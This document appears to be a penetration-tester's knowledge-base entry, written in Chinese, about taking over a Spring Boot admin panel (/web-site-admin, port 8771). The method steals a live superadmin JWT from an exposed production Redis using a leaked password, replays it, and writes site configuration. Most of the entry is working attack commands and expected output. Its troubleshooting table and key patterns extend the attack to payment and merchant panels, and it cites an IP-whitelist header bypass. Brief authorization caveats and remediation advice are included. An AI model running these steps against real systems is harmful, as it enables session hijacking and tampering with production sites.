# 官网后台 /web-site-admin：Redis 收割超管会话 JWT → 8771 接管 + 全站配置写

## 与既有条目的差异（先看，别重复造）

- **kb#39562**：MySQL 里读 `pass_word`（加盐 SHA256）+ 明文 `google_secret` → 离线还原口令 + 现算 TOTP → **登录**拿 JWT。需要破口令、需要 2FA。
- **kb#39604**：8991 的 `vietnam-travel-admin`，需要 `X-Forwarded-For` **绕 IP 白名单**，再重放 Redis JWT。
- **本条**：`/web-site-admin` 8771 **公网裸 IP 直达、无白名单层**；直接从生产 Redis 把**已登录超管会话**整条读走重放，**零口令破解、零 2FA、零伪造头**；并给出「写全站配置 → 回读 → 还原 → DB 逐字段对基线」的写影响闭环。

## 前置条件

| 项 | 要求 |
|---|---|
| 后台 | Spring Boot，context path `/web-site-admin`，独立端口（本例 8771），**公网裸 IP:端口可达**，前面无 CDN 改写 |
| 会话存储 | 生产 Redis 6379 公网可达，db0 内存在 `web-site-admin:token:<userId>`，值为**裸 JWT**（不是 Bearer 前缀） |
| 凭据 | Redis 口令来自泄露的应用配置：`application-prod.yml`（公开 Gitea/GitLab/GitHub 仓）、对象桶里的 fat JAR、或 MySQL 的配置表 |
| 会话特征 | JWT payload 明文含 `userId/loginAccount/roleId`；**未绑定来源 IP/UA**，TTL 数万秒 |
| 边界 | 写验证只用非资金字段（如 `remark`），唯一标记 + 立即回读 + 立即还原；不做批量写 |

## Step 0｜先确认哪个 IP:端口才是公网入口

同一套系统常见拆机部署：应用主机上的 8771 可能只绑内网/回环（本机 curl 直接 refused），对外的是另一台机器。

```bash
# 候选逐个试；也可先 nmap -n -Pn -p 8771 <CIDR>
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  'http://<IP>:8771/web-site-admin/api/login/v1/login'
```

连通性对照见 kb#39493（同后台 knife4j 无鉴权文档），可先 GET `/web-site-admin/v3/api-docs` 判定是否真的是该后台。

## Step 1｜从 Redis 取出活跃会话

```bash
redis-cli -h <REDIS_IP> -p 6379 -a '<REDACTED>'
> PING
# PONG / +OK
> SCAN 0 MATCH web-site-admin:token:* COUNT 1000
# 1) "0"
# 2) 1) "web-site-admin:token:<userId>"
> GET web-site-admin:token:<userId>
# eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VySWQiOiI8dXNlcklkPiIsImxvZ2luQWNjb3VudCI6...
> TTL web-site-admin:token:<userId>
# (integer) 53836    ← 数万秒 = 活体
```

解析 payload（base64url 第二段）拿到 `userId` / `loginAccount` / `roleId`：

```python
import base64, json
p = "<JWT 第二段>"
print(json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4))))
# {'userId': '...', 'loginAccount': '...', 'roleId': '...', 'exp': ...}
```

**确认是超级管理员**：用 DB `admin_role_info`（或后台角色接口）把 `roleId` 映射为角色名；`roleId=...` 对应「超级管理员」才算提权成立，普通运营账号不足以支撑 Critical。

注意事项：
- 生产库用 `SCAN`，**不要 `KEYS *`**（阻塞）。
- 前缀规律可直接套到同族后台：`new-pay-admin:token:*`、`merchant:token:*`、`xxx-admin:token:*`、`xxx:session:*`。
- 同一 Redis 里可能同时有多个后台/多个账号的会话，优先取 roleId 最高、TTL 最大的。

## Step 2｜只读验证会话确实生效（关键判据）

```bash
curl -sS --noproxy '*' \
  -H 'Content-Type: application/json' \
  -H 'Authorization: <裸 JWT，不加 Bearer>' \
  -d '{"userId":"<JWT 内的 userId>","pageNum":1,"pageSize":20}' \
  'http://<WEB_IP>:8771/web-site-admin/api/project/v1/list'
```

判据：

```json
{"code":200,"msg":"成功！","data":{"records":[{"projectId":1,"projectName":"<项目名>",
 "webSiteAddress":"https://<业务域>/","qrCodeAddress":"https://<静态域>/...","remark":"...","state":"0"}],
 "total":1}}
```

- `code:200` + 非空 `records` = 超管会话可用，且读到的是**生产**配置（项目数、站址、二维码都是生产值）。
- body 里的 `userId` 必须与 JWT payload 的 `userId` 一致，否则部分接口返回 `4000 当前登录过期`（存在二次比对）。
- 再用同 JWT 跑一遍只读面：`/api/user/v1/list`、`/api/project-contact/v1/list`、`/api/download-link/v1/list`、`/api/whiteList/v1/list`，均 `code:200` 即整块管理面真实可用。

## Step 3｜写权限闭环（受控写 + 回读 + 还原 + 对基线）

> 仅在授权范围内做；只碰非资金、非业务判定的展示字段（`remark` 这类），一次一个标记。

```bash
MARK="ARTX-I21431-PRODRW-$(date -u +%Y%m%dT%H%M%SZ)"

curl -sS --noproxy '*' \
  -H 'Content-Type: application/json' \
  -H 'Authorization: <裸 JWT>' \
  -d "{\"projectId\":1,\"projectName\":\"<原值>\",\"webSiteAddress\":\"<原值>\",
       \"qrCodeAddress\":\"<原值>\",\"remark\":\"$MARK\",\"state\":\"0\",\"userId\":\"<userId>\"}" \
  'http://<WEB_IP>:8771/web-site-admin/api/project/v1/update'
# → {"code":200,"msg":"成功！"}
```

四条证据要同时留：

1. 写接口返回 `code:200`；
2. 立刻回读 `project/v1/list`，`remark == $MARK`（证明落库不是内存假象）；
3. 有 DB 通道时旁证 `SELECT remark FROM web_site_admin.project_info WHERE project_id=1;` 同步变化；
4. **还原**：把 `remark` 写回原值，并把 `create_time`/`update_time` 显式复原（`update_time` 若原为 NULL 要写回 NULL），逐字段比对：

```python
baseline = {...}   # 写前完整快照
after    = {...}   # 还原后重查
assert baseline == after            # MATCH_BASELINE=True 才算干净
```

还原后必须逐字段一致（`project_id/project_name/web_site_address/qr_code_address/remark/state/create_time/update_time`）。有残留就是数据篡改，报告里要如实写。

## 判定成立的最小证据链

1. Redis `AUTH` 成功，`GET web-site-admin:token:*` 得到未过期 JWT（`TTL > 0`）。
2. JWT payload 的 `roleId` 经 DB `admin_role_info` 映射为**超级管理员**。
3. 裸 JWT 调 `/api/project/v1/list` → `code:200` 且返回生产项目数据。
4. `POST /api/project/v1/update` → `code:200`，回读命中唯一标记，DB 同步。
5. 还原后 DB 行 `MATCH_BASELINE=True`（无残留）。

## 常见失败原因（先排查，别误判不可利用）

| 现象 | 根因 | 对策 |
|---|---|---|
| 8771 连不上 / refused | 该主机 8771 只绑内网，公网入口在另一台机器 | 换 IP、先 nmap 扫 8771，或从 DB/配置里找真实对外地址 |
| 带 JWT 仍 `4000 当前登录过期` | token 已过期 / `userId` 与 payload 不一致 / 缺 `Content-Type` | `TTL` 确认；body 的 `userId` 用 payload 里的值 |
| `4102 未添加IP白名单` | 该实例有 IP 白名单层（多见于 8991 一类） | 走 kb#39604 的 XFF 绕过；本条场景本身不带白名单 |
| JWT 加了 `Bearer` 就 401/4000 | 该后台的 `Authorization` 是**裸 token** | 去掉 `Bearer ` 前缀 |
| 返回 200 但是 HTML / 代理页 | 本机有 TUN/系统代理 | `curl --noproxy '*'`；python 用 `requests trust_env=False` 或 `ProxyHandler({})` |
| `GET` 到空值 | 键在别的 db / 前缀拼错 | `INFO keyspace` 看 db；`SCAN MATCH *token*` 放宽 |
| `KEYS *` 后 Redis 卡住 | 大库全量遍历 | 只用 `SCAN` |
| 写后还原但 `update_time` 变了 | 没显式复原时间字段 | 按写前快照把 `update_time` 写回 NULL/原值 |

## 修复建议

- 会话令牌不要以裸 JWT 长期存放于可公网访问的 Redis；Redis 必须内网 + ACL + 强口令，口令不得进入任何仓库/配置文件。
- JWT 绑定设备/IP 指纹并缩短 TTL，服务端做会话吊销。
- 管理后台端口不对公网暴露；对 `project/v1/update` 等配置写接口加二次鉴权与审计。

## 脱敏

Redis 口令、JWT、项目名/业务域名、静态资源域、唯一标记样本在入库时均已替换为占位符或 `<REDACTED>`。